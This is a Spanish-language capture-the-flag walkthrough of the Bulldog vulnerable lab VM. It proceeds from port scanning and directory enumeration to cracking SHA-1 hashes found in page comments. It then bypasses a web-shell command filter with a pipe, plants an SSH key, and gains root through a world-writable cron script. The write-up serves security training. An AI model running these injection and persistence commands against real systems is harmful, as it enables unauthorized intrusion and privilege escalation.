Con un primer análisis detectamos los siguientes puertos abiertos:


	root@kali:~# nmap -p- 172.31.255.121
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-17 22:17 CET
	Nmap scan report for 172.31.255.121
	Host is up (0.0014s latency).
	Not shown: 65532 closed ports
	PORT     STATE SERVICE
	23/tcp   open  telnet
	80/tcp   open  http
	8080/tcp open  http-proxy
	MAC Address: 08:00:27:16:1D:5F (Oracle VirtualBox virtual NIC)

	Nmap done: 1 IP address (1 host up) scanned in 6.89 seconds

	root@kali:~# nmap -A 172.31.255.121
	Starting Nmap 7.70 ( https://nmap.org ) at 2018-12-17 22:17 CET                      
	Nmap scan report for 172.31.255.121                                                  
	Host is up (0.00057s latency).                                                       
	Not shown: 997 closed ports                                                          
	PORT     STATE SERVICE VERSION                                                       
	23/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)  
	| ssh-hostkey:                                                                       
	|   2048 20:8b:fc:9e:d9:2e:28:22:6b:2e:0e:e3:72:c5:bb:52 (RSA)                       
	|   256 cd:bd:45:d8:5c:e4:8c:b6:91:e5:39:a9:66:cb:d7:98 (ECDSA)                      
	|_  256 2f:ba:d5:e5:9f:a2:43:e5:3b:24:2c:10:c2:0a:da:66 (ED25519)                    
	80/tcp   open  http    WSGIServer 0.1 (Python 2.7.12)                                
	|_http-server-header: WSGIServer/0.1 Python/2.7.12                                   
	|_http-title: Bulldog Industries                                                     
	8080/tcp open  http    WSGIServer 0.1 (Python 2.7.12)                                
	|_http-server-header: WSGIServer/0.1 Python/2.7.12                                   
	|_http-title: Bulldog Industries                                                     
	MAC Address: 08:00:27:16:1D:5F (Oracle VirtualBox virtual NIC)                       
	Device type: general purpose                                                         
	Running: Linux 3.X|4.X
	OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
	OS details: Linux 3.2 - 4.9
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.57 ms 172.31.255.121

Listamos los directorios:

	Starting...
	[301] http://172.31.255.121/notice  (Redirect)
	    Redirect to: http://172.31.255.121/notice/
	[200] http://172.31.255.121/  (HTML document)
	[404] http://172.31.255.121/static/  (Not Found) (FAKE 404)
	[404] http://172.31.255.121/static/css/  (Not Found) (FAKE 404)
	[404] http://172.31.255.121/static/js/  (Not Found) (FAKE 404)
	[200] http://172.31.255.121/notice/  (HTML document)
	No interesting files detected ¯\_(ツ)_/¯
	http://172.31.255.121/
	http://172.31.255.121/static/

	[*] Execute: /usr/local/src/Osmedeus/plugins/dirsearch/dirsearch.py --plain-text-report=/usr/local/src/Osmedeus/workspaces/172.31.255.121/directory/172.31.255.121-dirsearch.txt -u "http://172.31.255.121" -e php,asp,aspx,jsp,js -t 20  


	 _|. _ _  _  _  _ _|_    v0.3.8
	(_||| _) (/_(_|| (_| )

	Extensions: php, asp, aspx, jsp, js | Threads: 20 | Wordlist size: 7489

	Error Log: /usr/local/src/Osmedeus/plugins/dirsearch/logs/errors-18-12-17_22-22-34.log

	Target: http://172.31.255.121

	[22:22:34] Starting: 
	[22:22:38] 301 -    0B  - /admin  ->  http://172.31.255.121/admin/     
	[22:22:38] 302 -    0B  - /admin/  ->  http://172.31.255.121/admin/login/?next=/admin/
	[22:22:38] 302 -    0B  - /admin/?/login  ->  http://172.31.255.121/admin/login/?next=/admin/%3F/login
	[22:22:39] 301 -    0B  - /admin/login  ->  http://172.31.255.121/admin/login/
	[22:22:48] 301 -    0B  - /dev  ->  http://172.31.255.121/dev/           
	[22:22:48] 200 -    3KB - /dev/
	[22:22:56] 200 -    1KB - /robots.txt

	Task Completed

En la página principal no encontramos nada:

	http://172.31.255.121/
	http://172.31.255.121/notice/

En el robots.txt encontramos lo siguiente:

	http://172.31.255.121/robots.txt
	  ________                                       _________.__                  .__                     .___
	 /  _____/  ___________  _____ _____    ____    /   _____/|  |__   ____ ______ |  |__   ___________  __| _/
	/   \  ____/ __ \_  __ \/     \\__  \  /    \   \_____  \ |  |  \_/ __ \\____ \|  |  \_/ __ \_  __ \/ __ | 
	\    \_\  \  ___/|  | \/  Y Y  \/ __ \|   |  \  /        \|   Y  \  ___/|  |_> >   Y  \  ___/|  | \/ /_/ | 
	 \______  /\___  >__|  |__|_|  (____  /___|  / /_______  /|___|  /\___  >   __/|___|  /\___  >__|  \____ | 
		\/     \/            \/     \/     \/          \/      \/     \/|__|        \/     \/           \/ 
				  ___ ___                __     ___________                    
				 /   |   \_____    ____ |  | __ \__    ___/___ _____    _____  
				/    ~    \__  \ _/ ___\|  |/ /   |    |_/ __ \\__  \  /     \ 
				\    Y    // __ \\  \___|    <    |    |\  ___/ / __ \|  Y Y  \
				 \___|_  /(____  /\___  >__|_ \   |____| \___  >____  /__|_|  /
				       \/      \/     \/     \/              \/     \/      \/ 

							You got owned

En la web-shell nos aparece el siguiente mensaje:

	http://172.31.255.121/dev/shell/
	Please authenticate with the server to use Web-Shell

En la página dev, encontramos una nueva web, en el código aparecen unos hash:

        http://172.31.255.121:8080/dev/
	Team Lead: alan@bulldogindustries.com<br><!--6515229daf8dbdc8b89fed2e60f107433da5f2cb-->
	Back-up Team Lead: william@bulldogindustries.com<br><br><!--38882f3b81f8f2bc47d9f3119155b05f954892fb-->
	Front End: malik@bulldogindustries.com<br><!--c6f7e34d5d08ba4a40dd5627508ccb55b425e279-->
	Front End: kevin@bulldogindustries.com<br><br><!--0e6ae9fe8af1cd4192865ac97ebf6bda414218a9-->
	Back End: ashley@bulldogindustries.com<br><!--553d917a396414ab99785694afd51df3a8a8a3e0-->
	Back End: nick@bulldogindustries.com<br><br><!--ddf45997a7e18a25ad5f5cf222da64814dd060d5-->
	Database: sarah@bulldogindustries.com<br><!--d8b8dd5e7f000b8dea26ef8428caf38c04466b3e-->

Con hashid identificamos que son del formato sha1:

	root@kali:~# hashid 38882f3b81f8f2bc47d9f3119155b05f954892fb
	Analyzing '38882f3b81f8f2bc47d9f3119155b05f954892fb'
	[+] SHA-1 

Introducimos todos los hashes en un fichero y probamos de ejecutar johnripper:

	root@kali:~# cat /tmp/hash.txt 
	6515229daf8dbdc8b89fed2e60f107434da5f2cb
	38882f3b81f8f2bc47d9f3119155b05f954892fb
	c6f7e34d5d08ba4a40dd5627508ccb55b425e279
	0e6ae9fe8af1cd4192865ac97ebf6bda414218a9
	553d917a396414ab99785694afd51df3a8a8a3e0
	ddf45997a7e18a25ad5f5cf222da64814dd060d5
	d8b8dd5e7f000b8dea26ef8428caf38c04466b3e

	root@kali:/tmp# john --format=Raw-SHA1 hash.txt 

Hemos encontrado una coincidencia:

	root@kali:~# cat .john/john.pot 
	$dynamic_26$ddf45997a7e18a25ad5f5cf222da64814dd060d5:bulldog

Es decir:

	Back End: nick@bulldogindustries.com<br><br><!--ddf45997a7e18a25ad5f5cf222da64814dd060d5-->
	bulldog


Con las credenciales nick/bulldog entramos a la administración de Django:

	http://172.31.255.121:8080/admin/login/?next=/admin/

Pero nos aparece el siguiente mensaje:

	Site administration
	You don't have permission to edit anything.

Volvemos a la web shell y ahora nos deja introducir unos comandos:

	http://172.31.255.121:8080/dev/shell/
	Welcome to Web-Shell! The world's most secure webshell. Web-Shell will prevent users from running dangerous shell commands. It does this by limiting the specific commands that can be run. A list of valid commands can be seen below.


	ifconfig
	ls
	echo
	pwd
	cat
	rm
	All commands are run on the server itself, so it is very important to update Web-Shell as soon as possible if a vulnerability is discovered.

	￼
	 ￼Run

	￼
Listamos todos los usuarios del sistema desde la shell:

	Command : cat /etc/passwd

	root:x:0:0:root:/root:/bin/bash
	daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
	bin:x:2:2:bin:/bin:/usr/sbin/nologin
	sys:x:3:3:sys:/dev:/usr/sbin/nologin
	sync:x:4:65534:sync:/bin:/bin/sync
	games:x:5:60:games:/usr/games:/usr/sbin/nologin
	man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
	lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
	mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
	news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
	uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
	proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
	www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
	backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
	list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
	irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
	gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
	nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
	systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
	systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false
	systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false
	systemd-bus-proxy:x:103:105:systemd Bus Proxy,,,:/run/systemd:/bin/false
	syslog:x:104:108::/home/syslog:/bin/false
	_apt:x:105:65534::/nonexistent:/bin/false
	lxd:x:106:65534::/var/lib/lxd/:/bin/false
	messagebus:x:107:111::/var/run/dbus:/bin/false
	uuidd:x:108:112::/run/uuidd:/bin/false
	dnsmasq:x:109:65534:dnsmasq,,,:/var/lib/misc:/bin/false
	bulldogadmin:x:1000:1000:bulldogadmin,,,:/home/bulldogadmin:/bin/bash
	django:x:1001:1001:,,,:/home/django:/bin/bash
	sshd:x:110:65534::/var/run/sshd:/usr/sbin/nologin

Con el usuario pwd, sabemos que estamos con el usuario django:

	Command : pwd
	/home/django/bulldog

Listamos los directorios del usuario django:

	Command : ls -liath /home/django/

	total 40K
	139330 drwxrwxr-x 3 django django 4.0K Dec 17 21:44 bulldog
	131698 drwxr-xr-x 5 django django 4.0K Sep 21  2017 .
	141827 -rw------- 1 django django  741 Sep 21  2017 .viminfo
	141868 drwx------ 2 django django 4.0K Sep 21  2017 .cache
	141861 drwxrwxr-x 2 django django 4.0K Aug 26  2017 .nano
	141806 -rw-r--r-- 1 django django    0 Aug 24  2017 .sudo_as_admin_successful
	141805 -rw-rw-r-- 1 django django  217 Aug 24  2017 .wget-hsts
	139374 -rw-r--r-- 1 django django  655 Aug 24  2017 .profile
	131772 -rw-r--r-- 1 django django  220 Aug 24  2017 .bash_logout
	139373 -rw-r--r-- 1 django django 3.7K Aug 24  2017 .bashrc
	    12 drwxr-xr-x 4 root   root   4.0K Aug 24  2017 ..


Abrimos el fichero que de la shell:

	Command : cat bulldog/views.py

	from django.shortcuts import render
	import subprocess

	commands = ['ifconfig','ls','echo','pwd','cat','rm']

	def homepage(request):
	    return render(request, 'index.html')

	def notice(request):
	    return render(request, 'notice.html')

	def dev(request):
	    return render(request, 'dev.html')

	def shell(request):
	    if request.method == "POST":
		command = request.POST.get("command", None)
		to_return = "Command : " + command + "\n\n"

		if validate(command):
		    execute = subprocess.check_output(command, shell=True)
		    to_return += execute
	  	elif ";" in command:
		    to_return += "INVALID COMMAND. I CAUGHT YOU HACKER! ';' CAN BE USED TO EXECUTE MULTIPLE COMMANDS!!"
		else:
		    to_return += "INVALID COMMAND. I CAUGHT YOU HACKER!"

		context = {'data': to_return}
		return render(request, 'shell.html', context)
	    return render(request, 'shell.html')

	def validate(command):
	    if any(com in command for com in commands) and ";" not in command:
		return True
	    return False


Como no podemos ejecutar multiples comandos ";" utilizaremos "|": 

	Command : echo test | mkdir /home/django/.ssh

Ahora copiamos nuestra llave SSH, para ello hay que crear una llave SSH de 1024 ya que la de 2048 excedia el maximo de caracteres a introducir:

	root@kali:/tmp# ssh-keygen -f test2 -t rsa -b 1024
	echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAAgQCbzg2USqeSVUbyUxDlMRa2q0Rdt0qTexnKC0uklMrjJRHLIAyII76fzKL0xHnD3QOWUMN3dDecINLt+zv77NvsCVP+IyFaEw9GGQyyOAsvi28xI7JC+LZRVK0JNSIF8+XagmBx8JeCkpeYcnNwoh1Rovoc149tbzMPPSfe6dOEgQ== root@kali" > /home/django/.ssh/authorized_keys 

Y probamos de acceder por SSH, estamos dentro:

	root@kali:/tmp# ssh -i test2 django@172.31.255.121 -p 23
	Welcome to Ubuntu 16.04.3 LTS (GNU/Linux 4.4.0-87-generic x86_64)

	 * Documentation:  https://help.ubuntu.com
	 * Management:     https://landscape.canonical.com
	 * Support:        https://ubuntu.com/advantage

	203 packages can be updated.
	104 updates are security updates.


	Last login: Wed Sep 20 19:35:44 2017
	django@bulldog:~$ 

Buscamos binarios con permisos SUID:

	django@bulldog:~$ find / -perm -u=s -type f 2>/dev/null 
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
	/usr/lib/policykit-1/polkit-agent-helper-1
	/usr/lib/openssh/ssh-keysign
	/usr/lib/eject/dmcrypt-get-device
	/usr/lib/snapd/snap-confine
	/usr/bin/passwd
	/usr/bin/pkexec
	/usr/bin/newgrp
	/usr/bin/at
	/usr/bin/sudo
	/usr/bin/newuidmap
	/usr/bin/chsh
	/usr/bin/newgidmap
	/usr/bin/gpasswd
	/usr/bin/chfn
	/bin/ping
	/bin/mount
	/bin/umount
	/bin/su
	/bin/ping6
	/bin/fusermount
	/bin/ntfs-3g

Buscando procesos ejecutados por root encontramos interesantes los siguientes:

	root       892  0.0  0.5  52704  2732 ?        S    15:15   0:00 sudo -u django python /home/django/bulldog/manage.py runserver 0.0.0.0:8080 --insecure
	root       873  0.0  0.0   4508   496 ?        Ss   15:15   0:00 /bin/sh -c cd /home/django/bulldog && sudo -u django python /home/django/bulldog/manage.py runserver 0.0.0.0:8080 --insecure

En el directorio vemos un fichero runAV que se ejecuta cada minuto como root el script "/.hiddenAVDirectory/AVApplication.py"

	django@bulldog:/etc/cron.d$ cat runAV 
	*/1 * * * * root /.hiddenAVDirectory/AVApplication.py

Si localizamos dicho script, vemos que tiene permisos de escritura, asi que vamos a crear el directorio .ssh y copiar nuestra key SSH:

	django@bulldog:/etc/cron.d$ ls -liath /.hiddenAVDirectory/AVApplication.py
	141860 -rwxrwxrwx 1 root root 157 Aug 25  2017 /.hiddenAVDirectory/AVApplication.py

	django@bulldog:~$ cat /.hiddenAVDirectory/AVApplication.py
	#!/usr/bin/env python

	# Just wanted to throw this placeholder here really quick.
	# We will put the full AV here when the vendor is done making it.
	# - Alan
	import os
	os.system('mkdir /root/.ssh && cp /home/django/.ssh/authorized_keys /root/.ssh/')


Ahora probamos a acceder via ssh con root:

	root@kali:/tmp# ssh -i test2 172.31.255.121 -p 23         
	root@bulldog:~# cat congrats.txt 
	Congratulations on completing this VM :D That wasn't so bad was it?

	Let me know what you thought on twitter, I'm @frichette_n

	As far as I know there are two ways to get root. Can you find the other one?

	Perhaps the sequel will be more challenging. Until next time, I hope you enjoyed!
	root@bulldog:~# 


